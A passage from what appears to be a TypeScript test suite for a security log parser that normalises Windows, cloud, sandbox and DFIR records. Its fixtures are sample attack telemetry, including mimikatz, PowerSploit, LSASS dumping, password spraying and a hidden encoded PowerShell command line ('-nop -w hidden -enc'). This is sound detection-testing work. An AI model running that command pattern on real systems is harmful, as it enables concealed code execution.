        rule_id: "AC_AWS_0001", severity: "HIGH", category: "S3",
        resource_name: "customer_exports", resource_type: "aws_s3_bucket",
        file: "storage/s3.tf", line: 12 },
      { rule_name: "unrestrictedIngressAccess",
        description: "Ensure security group does not allow ingress from 0.0.0.0/0 to port 22",
        rule_id: "AC_AWS_0227", severity: "MEDIUM", category: "Infrastructure Security",
        resource_name: "bastion_sg", resource_type: "aws_security_group",
        file: "network/sg.tf", line: 44 }],
    scan_summary: { iac_type: "terraform", violated_policies: 2, high: 1, medium: 1 } } }));
  ok(ts?.parserUsed === "terrascan-json",
    `3cu: the scan routes to the Terrascan parser (got ${ts?.parserUsed})`);
  ok(/AC_AWS_0001/.test(String(ts?.message)) && /AC_AWS_0227/.test(String(ts?.message)),
    `3cu: every violation is named, not just the first (got ${ts?.message})`);
  ok(/ingress from 0\.0\.0\.0\/0 to port 22/.test(String(ts?.message)),
    `3cu: the second finding's substance survives (got ${ts?.message})`);
  ok(/storage\/s3\.tf:12/.test(String(ts?.message)) && /network\/sg\.tf:44/.test(String(ts?.message)),
    `3cu: an IaC finding without its location is one nobody can go and fix (got ${ts?.message})`);
  ok(firesOn("Security Group Rule Allows All Traffic", String(ts?.message)) === true,
    `3cu: the rule for the dropped finding now matches it (msg=${ts?.message})`);
  ok(ts?.fields?.violationCount === 2 && ts?.fields?.filePath === "storage/s3.tf:12"
     && ts?.fields?.iacType === "terraform",
    `3cu: counts, location and IaC type are columns (got ${JSON.stringify(ts?.fields)})`);

  // InSpec published the control ID and only fell back to the title if the ID
  // were missing, which it never is. "cis-5.2.2" says nothing about what
  // failed; the title is the finding.
  const inspec: any = parseLogLine(JSON.stringify({ platform: { name: "ubuntu", release: "22.04" },
    profiles: [{ name: "cis-ubuntu2204-level1-server",
      title: "CIS Ubuntu Linux 22.04 LTS Benchmark Level 1 - Server",
      controls: [
        { id: "cis-1.1.1.1", title: "Ensure cramfs kernel module is not available",
          tags: { severity: "medium" },
          results: [{ status: "passed", code_desc: "Kernel Module cramfs is not loaded" }] },
        { id: "cis-5.2.2",
          title: "Ensure permissions on SSH private host key files are configured",
          tags: { severity: "high" },
          results: [{ status: "failed", code_desc: "File /etc/ssh/ssh_host_rsa_key mode" }] }] }],
    statistics: { duration: 1.2 } }));
  ok(inspec?.parserUsed === "chef-inspec-json",
    `3cu: the benchmark run routes to the InSpec parser (got ${inspec?.parserUsed})`);
  ok(/cis-5\.2\.2/.test(String(inspec?.message))
     && /Ensure permissions on SSH private host key files/.test(String(inspec?.message)),
    `3cu: the control ID AND what it means (got ${inspec?.message})`);
  ok(inspec?.level === "error",
    `3cu: a high-severity control failure is not a warning (got ${inspec?.level})`);
  ok(inspec?.fields?.failedCount === 1 && inspec?.fields?.findingType === "cis-5.2.2"
     && inspec?.fields?.platform === "ubuntu 22.04",
    `3cu: outcome, control and platform are columns (got ${JSON.stringify(inspec?.fields)})`);
  // A clean run must stay clean and must not list failures it does not have.
  const clean: any = parseLogLine(JSON.stringify({ platform: { name: "ubuntu", release: "22.04" },
    profiles: [{ name: "cis-ubuntu2204-level1-server", controls: [
      { id: "cis-1.1.1.1", title: "Ensure cramfs kernel module is not available",
        tags: { severity: "medium" },
        results: [{ status: "passed", code_desc: "not loaded" }] }] }] }));
  ok(clean?.level === "info" && !/\[.*\] cis-/.test(String(clean?.message)),
    `3cu: a passing run lists no failures (got ${clean?.level}/${clean?.message})`);
}

// ── 3cv. The Windows security events that had no JSON path at all ──────────
// A dedicated TEXT parser exists for each of these — parseWindowsAMSI,
// parseWindowsAppLocker, parseWindowsPrivilegeUse and the rest — and every one
// begins `if (_isJsonDoc(line)) return null`. They only ever handled the
// key=value syslog rendering. JSON is how modern Windows shippers send events
// (Winlogbeat, NXLog om_json, the Splunk UF's JSON sourcetype, Azure Monitor),
// and on that shape these records fell to the generic JSON handler: `info`,
// category `application`, the raw document as the message, and no user.
{
  const W = (o: any): any => parseLogLine(JSON.stringify(o));

  // AMSI caught PowerSploit in memory and Defender quarantined it.
  const amsi = W({ EventID: 1116, Channel: "Microsoft-Windows-Windows Defender/Operational",
    Computer: "FIN-WS-07.corp.local", TimeCreated: "2026-08-27T09:01:00.000Z",
    "Threat Name": "Trojan:PowerShell/Powersploit.A", "Detection Source": "AMSI",
    "Process Name": "powershell.exe", User: "CORP\\jdoe", "Severity Name": "Severe",
    Action: "Quarantine" });
  ok(amsi?.parserUsed === "windows-security-audit-json",
    `3cv: the AMSI detection has a JSON path (got ${amsi?.parserUsed})`);
  ok(amsi?.level === "error" && amsi?.action === "block",
    `3cv: malware quarantined is not informational (got ${amsi?.level}/${amsi?.action})`);
  ok(amsi?.fields?.threatName === "Trojan:PowerShell/Powersploit.A"
     && amsi?.fields?.detectionSource === "AMSI",
    `3cv: what was found and what found it (got ${JSON.stringify(amsi?.fields)})`);
  ok(amsi?.hostname === "FIN-WS-07.corp.local" && amsi?.user === "jdoe" && amsi?.fields?.userDomain === "CORP",
    `3cv: which machine and whose session (got ${amsi?.hostname}/${amsi?.user})`);

  // AppLocker BLOCKED mimikatz. 8004 is an enforcement id; 8003 is audit-only
  // and must not read as a block, because there the binary ran.
  const al = W({ EventID: 8004, Channel: "Microsoft-Windows-AppLocker/EXE and DLL",
    Computer: "FIN-WS-07.corp.local", TimeCreated: "2026-08-27T09:02:00.000Z",
    PolicyName: "EXE", FilePath: "%OSDRIVE%\\USERS\\JDOE\\DOWNLOADS\\MIMIKATZ.EXE" });
  ok(al?.level === "error" && al?.action === "block" && al?.category === "application_control",
    `3cv: a blocked executable is an enforcement event (got ${al?.level}/${al?.action}/${al?.category})`);
  ok(al?.fields?.fileName === "MIMIKATZ.EXE",
    `3cv: what AppLocker stopped (got ${al?.fields?.fileName})`);
  ok(/AppLocker blocked an executable/.test(String(al?.message)),
    `3cv: the event names the behaviour, not "Windows event 8004" (got ${al?.message})`);
  const alAudit = W({ EventID: 8003, Channel: "Microsoft-Windows-AppLocker/EXE and DLL",
    Computer: "FIN-WS-07.corp.local", PolicyName: "EXE",
    FilePath: "%OSDRIVE%\\USERS\\JDOE\\TOOL.EXE" });
  ok(!alAudit?.action,
    `3cv: an audit-only AppLocker record did NOT block anything (got ${alAudit?.action})`);

  // NTLM: 0xC000006A is a bad password — what a spray produces in bulk.
  const ntlm = W({ EventID: 4776, Channel: "Security", Computer: "DC-01.corp.local",
    TimeCreated: "2026-08-27T09:04:00.000Z", TargetUserName: "administrator",
    Workstation: "WKS-99", Status: "0xC000006A" });
  ok(ntlm?.user === "administrator" && ntlm?.fields?.targetObject === "WKS-99",
    `3cv: which account, sprayed from which workstation (got ${ntlm?.user}/${ntlm?.fields?.targetObject})`);
  ok(ntlm?.fields?.outcome === "failure" && ntlm?.level === "warn",
    `3cv: a rejected credential is not info (got ${ntlm?.fields?.outcome}/${ntlm?.level})`);
  // A VALIDATED credential is the overwhelming majority of this stream.
  const ntlmOk = W({ EventID: 4776, Channel: "Security", Computer: "DC-01.corp.local",
    TargetUserName: "jdoe", Workstation: "WKS-02", Status: "0x0" });
  ok(ntlmOk?.level === "info" && ntlmOk?.fields?.outcome === "success",
    `3cv: a successful validation stays quiet (got ${ntlmOk?.level}/${ntlmOk?.fields?.outcome})`);

  // SeDebugPrivilege is the prerequisite for reading another process's memory.
  const priv = W({ EventID: 4672, Channel: "Security", Computer: "DC-01.corp.local",
    SubjectUserName: "svc_backup", SubjectDomainName: "CORP",
    PrivilegeList: "SeDebugPrivilege SeTcbPrivilege SeBackupPrivilege" });
  ok(priv?.level === "error" && priv?.user === "svc_backup",
    `3cv: SeDebugPrivilege is not a routine assignment (got ${priv?.level}/${priv?.user})`);
  ok(/SeDebugPrivilege/.test(String(priv?.fields?.privileges)),
    `3cv: which privileges (got ${priv?.fields?.privileges})`);

  // Auditing switched OFF is an attacker removing the record of what follows.
  const pol = W({ EventID: 4719, Channel: "Security", Computer: "DC-01.corp.local",
    SubjectUserName: "admin", CategoryId: "System",
    AuditPolicyChanges: "Success removed, Failure removed" });
  ok(pol?.level === "error" && pol?.category === "defense_evasion",
    `3cv: audit policy being removed is defense evasion (got ${pol?.level}/${pol?.category})`);
  ok(/Success removed, Failure removed/.test(String(pol?.message)) && pol?.user === "admin",
    `3cv: what changed and who changed it (got ${pol?.message})`);

  // Domain Admins: the group whose membership ends an incident.
  const grp = W({ EventID: 4728, Channel: "Security", Computer: "DC-01.corp.local",
    SubjectUserName: "admin", MemberName: "CN=jdoe,OU=Users,DC=corp,DC=local",
    TargetUserName: "Domain Admins" });
  ok(grp?.level === "error",
    `3cv: an addition to Domain Admins is not a warning (got ${grp?.level})`);
  // The group, the member and the admin who did it are THREE principals.
  ok(grp?.fields?.targetGroup === "Domain Admins"
     && grp?.fields?.targetUser === "CN=jdoe,OU=Users,DC=corp,DC=local"
     && grp?.user === "admin",
    `3cv: group, member and actor are distinct (got ${JSON.stringify(grp?.fields)}/${grp?.user})`);
  ok(!/member="Domain Admins"/.test(String(grp?.message)),
    `3cv: the member is not the group's own name (got ${grp?.message})`);
  // An ordinary group is not Domain Admins.
  const grpOk = W({ EventID: 4728, Channel: "Security", Computer: "DC-01.corp.local",
    SubjectUserName: "admin", MemberName: "CN=temp,OU=Users,DC=corp,DC=local",
    TargetUserName: "Print Operators Readers" });
  ok(grpOk?.level === "warn",
    `3cv: adding to an ordinary group stays at warn (got ${grpOk?.level})`);

  // WFP blocked an outbound connection from a fake svchost under \users\public.
  const wfp = W({ EventID: 5157, Channel: "Security", Computer: "FIN-WS-07.corp.local",
    Application: "\\device\\harddiskvolume2\\users\\public\\svchost.exe",
    SourceAddress: "10.4.9.7", SourcePort: "51999", DestAddress: "203.0.113.9",
    DestPort: "443", Protocol: "6" });
  ok(wfp?.action === "block" && wfp?.category === "firewall",
    `3cv: WFP 5157 means the connection was blocked (got ${wfp?.action}/${wfp?.category})`);
  ok(wfp?.sourceIp === "10.4.9.7" && wfp?.destinationIp === "203.0.113.9" && wfp?.port === 443,
    `3cv: both ends and the service port (got ${wfp?.sourceIp} → ${wfp?.destinationIp}:${wfp?.port})`);
  ok(wfp?.protocol === "tcp",
    `3cv: protocol 6 is TCP, not the digit (got ${wfp?.protocol})`);
  ok(wfp?.fields?.fileName === "svchost.exe",
    `3cv: the binary that tried to call out (got ${wfp?.fields?.fileName})`);

  // A file access still names the file and the person.
  const obja = W({ EventID: 4663, Channel: "Security", Computer: "FS-01.corp.local",
    SubjectUserName: "jdoe", ObjectType: "File",
    ObjectName: "C:\\Finance\\payroll_2026.xlsx", AccessMask: "0x2",
    ProcessName: "C:\\Windows\\explorer.exe" });
  ok(obja?.user === "jdoe" && obja?.fields?.targetObject === "C:\\Finance\\payroll_2026.xlsx",
    `3cv: who touched which file (got ${obja?.user}/${obja?.fields?.targetObject})`);

  // The parsers that already owned their event IDs must keep them.
  const logon = W({ EventID: 4625, Channel: "Security", Computer: "DC-01",
    TargetUserName: "jdoe", LogonType: 3, IpAddress: "10.0.0.9", Status: "0xC000006D" });
  ok(logon?.parserUsed !== "windows-security-audit-json",
    `3cv: 4625 still belongs to the logon parser (got ${logon?.parserUsed})`);
  const ps = W({ EventID: 4104, Channel: "Microsoft-Windows-PowerShell/Operational",
    Computer: "W1", ScriptBlockText: "Get-Date", UserId: "CORP\\jdoe" });
  ok(ps?.parserUsed === "parseWindowsPowerShellJson",
    `3cv: 4104 still belongs to the PowerShell parser (got ${ps?.parserUsed})`);
  // …and that parser now reads the channel's own `UserId` casing, instead of
  // rendering the literal `user=?` beside a record that names the account.
  ok(ps?.user === "jdoe" && ps?.fields?.userDomain === "CORP" && !/user=\?/.test(String(ps?.message)),
    `3cv: the PowerShell record names who ran it (got ${ps?.user}/${ps?.message})`);
}

// ── 3cw. An Orca finding wearing Claroty's name ────────────────────────────
{
  const orca = { asset_name: "prod-db-01", asset_type: "vm", alert_id: "orca-991",
    type_string: "Publicly accessible database", risk_level: "critical",
    state: { status: "open", created_at: "2026-08-27T10:03:00Z" },
    cloud_provider: "aws", cloud_account_id: "123456789012",
    asset_unique_id: "arn:aws:rds:us-east-1:123456789012:db:prod-db-01",
    description: "RDS instance is reachable from 0.0.0.0/0" };
  const o: any = parseLogLine(JSON.stringify(orca));
  // `alert_id` + `asset_type` is not a Claroty record — it is two of the most
  // generic keys in security tooling. Accepting them claimed this cloud
  // finding outright and rendered `Claroty: alert=orca-991 asset_type=vm` at
  // `info` under `ot-security`: a critical cloud exposure filed as a
  // plant-floor event, on the wrong product, below every threshold.
  ok(o?.parserUsed === "parseOrcaCNAPPJson",
    `3cw: an Orca finding is not a Claroty record (got ${o?.parserUsed})`);
  ok(o?.category === "cloud_security",
    `3cw: nor an OT one (got ${o?.category})`);
  // `risk_level` is Orca's OWN severity field and was in no chain, so every
  // Orca finding fell to the "info" default.
  ok(o?.level === "error",
    `3cw: a critical cloud exposure is not informational (got ${o?.level})`);
  ok(/Publicly accessible database/.test(String(o?.message)),
    `3cw: the finding class is in the text (got ${o?.message})`);
  ok(o?.hostname === "prod-db-01",
    `3cw: the resource the finding is about (got ${o?.hostname})`);
  ok(o?.fields?.vendorSeverity === "critical" && o?.fields?.findingType === "Publicly accessible database"
     && o?.fields?.accountId === "123456789012",
    `3cw: severity, class and account are columns (got ${JSON.stringify(o?.fields)})`);
  // A LOW Orca finding must still read low — the level now tracks risk_level
  // in both directions rather than being pinned to a default.
  const oLow: any = parseLogLine(JSON.stringify({ ...orca, risk_level: "informational",
    alert_id: "orca-992", type_string: "Unused security group" }));
  ok(oLow?.level === "info",
    `3cw: an informational finding stays info (got ${oLow?.level})`);
  // And a genuine Claroty record must still reach its own parser.
  const clar: any = parseLogLine(JSON.stringify({ claroty_version: "3.2.1", asset_type: "PLC" }));
  ok(clar?.parserUsed === "parseClarotyPlatformJson",
    `3cw: Claroty's own marker still routes to Claroty (got ${clar?.parserUsed})`);

  // ── WildFire: a sandbox verdict with a digest ───────────────────────────
  const wf: any = parseLogLine(JSON.stringify({ type: "wildfire", verdict: "malware",
    sha256: "9f2c4a1b8e7d6c5b4a39281706f5e4d3c2b1a09f8e7d6c5b4a3928170605f4e3",
    filename: "invoice_08272026.exe", file_type: "PE", submit_time: "2026-08-27T10:01:00Z",
    src_ip: "10.4.9.7", dst_ip: "203.0.113.9", user: "corp\\jdoe", app: "web-browsing",
    severity: "high", malware_family: "Emotet" }));
  ok(wf?.parserUsed === "wildfire-json",
    `3cw: the WildFire verdict has a parser (got ${wf?.parserUsed})`);
  ok(wf?.level === "error" && wf?.fields?.threatName === "Emotet",
    `3cw: a malware verdict names the family and is not info (got ${wf?.level}/${wf?.fields?.threatName})`);
  ok(Array.isArray(wf?.iocs) && wf.iocs[0].startsWith("sha256:")
     && wf.iocs[0].length === 71,
    `3cw: the whole digest becomes an indicator (got ${JSON.stringify(wf?.iocs)})`);
  ok(wf?.user === "jdoe" && wf?.fields?.userDomain === "corp" && wf?.sourceIp === "10.4.9.7",
    `3cw: who downloaded it and from which host (got ${wf?.user}/${wf?.sourceIp})`);
  // WildFire is a SANDBOX — it returns a verdict; the firewall acts, and that
  // is a different record.
  ok(!wf?.action,
    `3cw: a sandbox renders no enforcement verdict (got ${wf?.action})`);
  // A benign verdict is the overwhelming majority of this stream.
  const wfOk: any = parseLogLine(JSON.stringify({ type: "wildfire", verdict: "benign",
    sha256: "1111111111111111111111111111111111111111111111111111111111111111",
    filename: "report.pdf", file_type: "PDF", src_ip: "10.4.9.8" }));
  ok(wfOk?.level === "info",
    `3cw: a benign verdict stays quiet (got ${wfOk?.level})`);
  // The gate needs a real digest, not any JSON with a `verdict`.
  ok(parseLogLine(JSON.stringify({ verdict: "clean", note: "unrelated" }))?.parserUsed
       !== "wildfire-json",
    `3cw: a bare "verdict" is not a WildFire report`);

  // ── Velociraptor: a DFIR collection ─────────────────────────────────────
  const v: any = parseLogLine(JSON.stringify({ Timestamp: "2026-08-27T10:00:00Z",
    ClientId: "C.1234abcd5678ef90", Flow: { artifact: "Windows.Detection.Lsass", state: "FINISHED" },
    Fqdn: "FIN-WS-07.corp.local", OSPath: "C:\\Users\\Public\\dump.dmp",
    ProcessName: "rundll32.exe", User: "CORP\\jdoe",
    EventMessage: "LSASS memory dump artifact collected" }));
  ok(v?.parserUsed === "velociraptor-flow-json",
    `3cw: the flow result has a parser (got ${v?.parserUsed})`);
  ok(v?.level === "error" && v?.hostname === "FIN-WS-07.corp.local",
    `3cw: an LSASS detection artifact is not routine (got ${v?.level}/${v?.hostname})`);
  ok(v?.fields?.findingType === "Windows.Detection.Lsass" && v?.fields?.filePath === "C:\\Users\\Public\\dump.dmp",
    `3cw: what was hunted for and what it found (got ${JSON.stringify(v?.fields)})`);
  // A DFIR collector RETRIEVES evidence; it contains nothing.
  ok(!v?.action,
    `3cw: a collector renders no verdict (got ${v?.action})`);
  // A routine inventory collection is not a detection.
  const vInv: any = parseLogLine(JSON.stringify({ ClientId: "C.abcdef0123456789",
    Flow: { artifact: "Generic.Client.Info", state: "FINISHED" }, Fqdn: "WKS-02" }));
  ok(vInv?.level === "info",
    `3cw: an inventory artifact stays info (got ${vInv?.level})`);
  ok(parseLogLine(JSON.stringify({ ClientId: "not-a-velociraptor-id",
    Flow: { artifact: "X" } }))?.parserUsed !== "velociraptor-flow-json",
    `3cw: the C.<hex> client id is required`);
}

// ── 3cx. %%2313 is not a reason ────────────────────────────────────────────
{
  // `FailureReason` on a 4625 is a SUBSTITUTION CODE, not text: Windows ships
  // `%%2313` and the Event Viewer resolves it against the provider's message
  // table at display time. A forwarder sends the raw code, so the record read
  // `reason=%%2313` — an opaque number where the answer should be. %%2313 is
  // "unknown user name or bad password", the single most common brute-force
  // indicator there is.
  const bad: any = parseLogLine(JSON.stringify({ "@timestamp": "2026-08-08T14:22:31.847Z",
    event: { code: "4625", action: "logon-failed" },
    winlog: { channel: "Security", computer_name: "fin-dc-01.corp.example",
      event_data: { TargetUserName: "amcguire", TargetDomainName: "CORP",
        IpAddress: "10.44.2.117", LogonType: "3", Status: "0xc000006d",
        FailureReason: "%%2313" } },
    host: { name: "fin-dc-01.corp.example" } }));
  ok(/unknown user name or bad password/i.test(String(bad?.message)),
    `3cx: the reason is the reason, not a substitution code (got ${bad?.message})`);
  // The raw code stays alongside it, so a rule already keyed on `%%2313` keeps
  // matching — this added an answer, it did not replace an identifier.
  ok(/%%2313/.test(String(bad?.message)),
    `3cx: the code survives for anything already keyed on it (got ${bad?.message})`);
  ok(bad?.user === "amcguire" && bad?.fields?.userDomain === "CORP" && bad?.sourceIp === "10.44.2.117",
    `3cx: the sprayed account and its source (got ${bad?.user}/${bad?.sourceIp})`);
  const locked: any = parseLogLine(JSON.stringify({ EventID: 4625, Computer: "dc-01",
    TargetUserName: "svc", TargetDomainName: "CORP", LogonType: "3",
    FailureReason: "%%2307", Status: "0xc0000234", IpAddress: "10.4.4.4" }));
  ok(/account currently locked out/i.test(String(locked?.message)),
    `3cx: a lockout reads as a lockout (got ${locked?.message})`);
  // An UNRECOGNISED code must stay visible rather than vanish.
  const unknown: any = parseLogLine(JSON.stringify({ EventID: 4625, Computer: "dc-01",
    TargetUserName: "svc", LogonType: "3", FailureReason: "%%9999" }));
  ok(/%%9999/.test(String(unknown?.message)),
    `3cx: an unmapped code is still shown (got ${unknown?.message})`);
  // A reason that is ALREADY text passes through untouched.
  const text: any = parseLogLine(JSON.stringify({ EventID: 4625, Computer: "dc-01",
    TargetUserName: "svc", LogonType: "3", FailureReason: "Account currently disabled" }));
  ok(/Account currently disabled/.test(String(text?.message)),
    `3cx: an already-resolved reason is not discarded (got ${text?.message})`);
  // …and the `?` fillers are gone: a sparse success carries no `from=?`/`auth=?`.
  const okLogon: any = parseLogLine(JSON.stringify({ EventID: 4624, Computer: "dc-01",
    TargetUserName: "jdoe", TargetDomainName: "CORP", LogonType: "3" }));
  ok(!/=\?/.test(String(okLogon?.message)),
    `3cx: no "?" fillers for fields the record does not carry (got ${okLogon?.message})`);

  // ── Two more truncated digests, and the last of them ────────────────────
  const H = "908b64b1971a979cf1e2a3b4c5d6e7f8091a2b3c4d5e6f708192a3b4c5d6e7f8";
  const s1: any = parseLogLine(JSON.stringify({ eventType: "IP Connect",
    agentId: "1885234567890123456", srcIp: "10.22.8.41", dstIp: "203.0.113.90",
    srcPort: 51234, dstPort: 443, processName: "powershell.exe",
    trueUser: "CORP\\jrivera", endpointName: "FIN-WS-014", fileSha256: H,
    timestamp: "2026-05-02T14:22:11.000Z" }));
  ok(String(s1?.message).includes(H) && !/\.\.\./.test(String(s1?.message)),
    `3cx: SentinelOne publishes the whole digest (got ${s1?.message})`);
  const sysmon: any = parseLogLine(JSON.stringify({ EventTime: "2026-08-09 14:22:31",
    Hostname: "FIN-WS-2214", Channel: "Microsoft-Windows-Sysmon/Operational", EventID: 1,
    Image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    CommandLine: "powershell.exe -nop -w hidden -enc SQBFAFgA", User: "CORP\\amcguire",
    ParentImage: "C:\\Windows\\System32\\cmd.exe",
    Hashes: "SHA256=7F83B1657FF1FC53B92DC18148A1D65DFC2D4B1FA3D677284ADDD200126D9069" }));
  ok(/7F83B1657FF1FC53B92DC18148A1D65DFC2D4B1FA3D677284ADDD200126D9069/i.test(String(sysmon?.message)),
    `3cx: Sysmon's Hashes is not cut mid-digest (got ${sysmon?.message})`);

  // ── Empty assignments on records that simply do not carry the field ─────
  // slapd writes the bind DN and client address on the BIND line and the code
  // on the RESULT line, so a RESULT record rendered `dn= ip=`.
  const ldap: any = parseLogLine(
    "Aug  8 14:22:31 ldap-01 slapd[901]: conn=48213 op=1 RESULT tag=97 err=49 qtime=0.000012 etime=0.001204 text=");
  ok(!/\bdn=(?:\s|$)/.test(String(ldap?.message)) && !/\bip=(?:\s|$)/.test(String(ldap?.message)),
    `3cx: a RESULT line does not claim an empty DN (got ${ldap?.message})`);
  ok(/err=49/.test(String(ldap?.message)),
    `3cx: the code it DOES carry survives (got ${ldap?.message})`);
  // An osquery pack row carries only the columns its query selected.
  const osq: any = parseLogLine(JSON.stringify({ name: "pack_incident-response_launchd",
    hostIdentifier: "FIN-MBP-0412", calendarTime: "Sun Aug  9 14:22:31 2026 UTC",
    columns: { path: "/Library/LaunchDaemons/com.update.helper.plist",
      program_arguments: "/Users/Shared/.update_helper -silent", run_at_load: "1" },
    action: "added" }));
  ok(!/\buser=(?:\s|$)/.test(String(osq?.message)) && !/\bpid=(?:\s|$)/.test(String(osq?.message)),
    `3cx: a launchd row has no user or pid to report (got ${osq?.message})`);
  ok(/com\.update\.helper\.plist/.test(String(osq?.message)),
    `3cx: the persistence path it does carry (got ${osq?.message})`);
  // An Azure Front Door WAF block with no request URI.
  const afd: any = parseLogLine(JSON.stringify({ time: "2026-07-20T13:00:00.000Z",
    properties: { clientIp: "185.220.101.44", action: "Block", ruleName: "SQLI-942100",
      ruleGroup: "SQLI" } }));
  ok(!/uri=""/.test(String(afd?.message)),
    `3cx: no empty quoted URI (got ${afd?.message})`);
  ok(/rule=SQLI-942100/.test(String(afd?.message)) && afd?.action === "block",
    `3cx: the rule and the verdict survive (got ${afd?.message}/${afd?.action})`);
}

// ── 3cy. Addresses that were in the record and in no column ────────────────
// Found by sweeping every realistic corpus record for a public address in the
// raw line with no address column set. Three of the sweep's hits were CORRECT
// parser behaviour and are pinned as such below — a CIS control number
// (1.1.1.1), a Rails version (7.1.3.4) and an installer version are not
// addresses, and promoting an IP-shaped token would put a fictional connection
// in front of an analyst.
{
  // A Centrify PrivilegeElevation carrying `session_id: "s-9001"` matched the
  // AWS SSM gate's `^s-[0-9a-f]` heuristic and was filed as "AWS SSM: session
  // target=? initiator=? status=?" — a privilege elevation for `mallory` on
  // prod-app-01, with the user, the system and the source address all dropped,
  // under a product the customer may not run. A Centrify parser exists and
  // matches this record exactly; it was losing the race.
  const cen: any = parseLogLine(JSON.stringify({ privilege_service: true,
    centrify_event: "PrivilegeElevation", timestamp: "2026-08-03T10:00:00Z",
    severity: "high", message: "Privilege elevation granted for dzdo", user: "mallory",
    session_id: "s-9001", system_name: "prod-app-01", src_ip: "203.0.113.9" }));
  ok(cen?.parserUsed !== "parseAWSSSMJson",
    `3cy: a Centrify record is not an AWS SSM session (got ${cen?.parserUsed})`);
  ok(cen?.user === "mallory" && cen?.sourceIp === "203.0.113.9",
    `3cy: who elevated, and from where (got ${cen?.user}/${cen?.sourceIp})`);
  ok(cen?.hostname === "prod-app-01",
    `3cy: the host it was elevated ON (got ${cen?.hostname})`);
  // A genuine SSM record must still reach the SSM parser.
  const ssm: any = parseLogLine(JSON.stringify({ eventType: "StartSession",
    sessionId: "s-0abc123def456", target: "i-0abc123def456789", initiatorId: "jrivera",
    status: "Connected", documentName: "SSM-SessionManagerRunShell" }));
  ok(ssm?.parserUsed === "parseAWSSSMJson",
    `3cy: an AWS-shaped record still routes to SSM (got ${ssm?.parserUsed})`);

  // Defender for IoT: `sourceDevice` and `destDevice` are the two ends of the
  // OT flow — which station programmed which controller — and neither was read.
  const iot: any = parseLogLine(JSON.stringify({ alert: {
      title: "Unauthorized PLC programming attempt",
      alertType: "ICS_UNAUTHORIZED_PLC_PROGRAMMING", severity: "Major",
      deviceId: "plc-line4-07", engine: "Policy Violation",
      sourceDevice: "10.80.4.19", destDevice: "10.80.4.51", protocol: "S7" },
    sensorId: "ot-sensor-fl4", timestamp: "2026-08-08T14:22:31Z" }));
  ok(iot?.sourceIp === "10.80.4.19" && iot?.destinationIp === "10.80.4.51",
    `3cy: which station programmed which controller (got ${iot?.sourceIp} → ${iot?.destinationIp})`);
  ok(iot?.fields?.findingType === "ICS_UNAUTHORIZED_PLC_PROGRAMMING",
    `3cy: the alert class is a column (got ${JSON.stringify(iot?.fields)})`);

  // ExtraHop participants are not always `object_type: "ipaddr"` — a `device`
  // participant's `object_value` IS the address, and a detection naming both
  // ends by device carried neither.
  const eh: any = parseLogLine(JSON.stringify({ id: "9f3c1b2d", risk_score: 85,
    categories: ["sec.exploit", "sec.lateral"], title: "SMB/CIFS Brute Force",
    update_time: 1786198951000, detection_type: "smb_brute_force",
    participants: [{ role: "offender", object_type: "device", object_value: "10.44.2.117" },
                   { role: "victim", object_type: "device", object_value: "10.20.8.44" }] }));
  ok(eh?.sourceIp === "10.44.2.117" && eh?.destinationIp === "10.20.8.44",
    `3cy: a device participant's value is its address (got ${eh?.sourceIp} → ${eh?.destinationIp})`);
  // …but a device named by HOSTNAME must not become a fabricated address.
  const ehName: any = parseLogLine(JSON.stringify({ id: "x", risk_score: 85,
    categories: ["sec.attack"], title: "T", update_time: 1786198951000,
    participants: [{ role: "offender", object_type: "device", object_value: "WKS-22" }] }));
  ok(!ehName?.sourceIp,
    `3cy: a hostname is not promoted to an address (got ${ehName?.sourceIp})`);

  // Splunk ES: `src` and `dest` are CIM field names, and on a brute-force
  // notable they are the attacking address and the host it reached.
  const es: any = parseLogLine(JSON.stringify({ event_id: "8F4A@@notable@@a3f5",
    search_name: "Access - Brute Force Access Behavior Detected - Rule",
    security_domain: "access", severity: "high", urgency: "high", status_label: "New",
    src: "203.0.113.201", dest: "10.14.3.22", risk_score: 75,
    timestamp: "2026-08-07T08:15:00.000Z" }));
  ok(es?.sourceIp === "203.0.113.201" && es?.destinationIp === "10.14.3.22",
    `3cy: the notable names an attacker and a target (got ${es?.sourceIp} → ${es?.destinationIp})`);

  // WALLIX: `source=` is the address a privileged session came FROM — on a
  // bastion, the difference between the office and the internet.
  const wab: any = parseLogLine(
    "Jul 21 11:35:12 bastion01 WALLIX Bastion: session_id=WAB-88213 user=ops.admin "
    + "target=root@db01.internal protocol=SSH action=open source=203.0.113.31");
  ok(wab?.sourceIp === "203.0.113.31" && wab?.user === "ops.admin",
    `3cy: where the privileged session came from (got ${wab?.sourceIp}/${wab?.user})`);

  // Proofpoint: `phish` matched TAP's own `phishScore=` field, so a real
  // malware block was filed as a phishing-SIMULATION training event. Security
  // Awareness runs fake phishing at your own staff; TAP blocks real mail.
  const tap: any = parseLogLine(
    'Aug  8 12:38:07 tap-relay proofpoint-tap: messagesBlocked threatType=attachment '
    + 'threatStatus=active sender="billing@invoice-secure.example" recipient="ap@corp.example" '
    + 'subject="Overdue invoice 88213" classification=malware senderIP=198.51.100.203 '
    + 'malwareScore=100 phishScore=0');
  ok(tap?.parserUsed === "proofpoint-tap-syslog",
    `3cy: a real malware block is not a training simulation (got ${tap?.parserUsed})`);
  ok(tap?.level === "error" && tap?.sourceIp === "198.51.100.203",
    `3cy: scored 100 and blocked, from a nameable relay (got ${tap?.level}/${tap?.sourceIp})`);

  // ── The sweep's own false positives, pinned as correct behaviour ────────
  // A CIS control number and a Rails version are IP-SHAPED and are not
  // addresses. Promoting either would put a fictional connection in front of
  // an analyst, which is worse than the empty column.
  const cis: any = parseLogLine(JSON.stringify({ platform: { name: "ubuntu", release: "22.04" },
    profiles: [{ name: "cis-ubuntu2204-level1-server", controls: [
      { id: "cis-1.1.1.1", title: "Ensure cramfs kernel module is not available",
        tags: { severity: "medium" }, results: [{ status: "passed", code_desc: "not loaded" }] }] }] }));
  ok(!cis?.sourceIp && !cis?.destinationIp,
    `3cy: a CIS control number is not an address (got ${cis?.sourceIp})`);
}

// ── 3cz. Parsers that claimed a record and extracted nothing from it ───────
// Found by sweeping every realistic corpus record for one where the parser
// claimed it, echoed the input as the message, and populated NO typed column
// at all. Most hits were legitimate — an application log line genuinely has no
// user or address to extract — but three carried their whole meaning in text
// that reached no column.
{
  // An auditd PATH record's `name=` is the FILE the audit rule fired on, and
  // it was read by nothing: `type=PATH … name="/etc/shadow"` reached storage
  // as `info` with no target. The file is the entire content of a PATH record
  // — an audit rule exists to say which path was touched, and the shadow file
  // is why the rule is there.
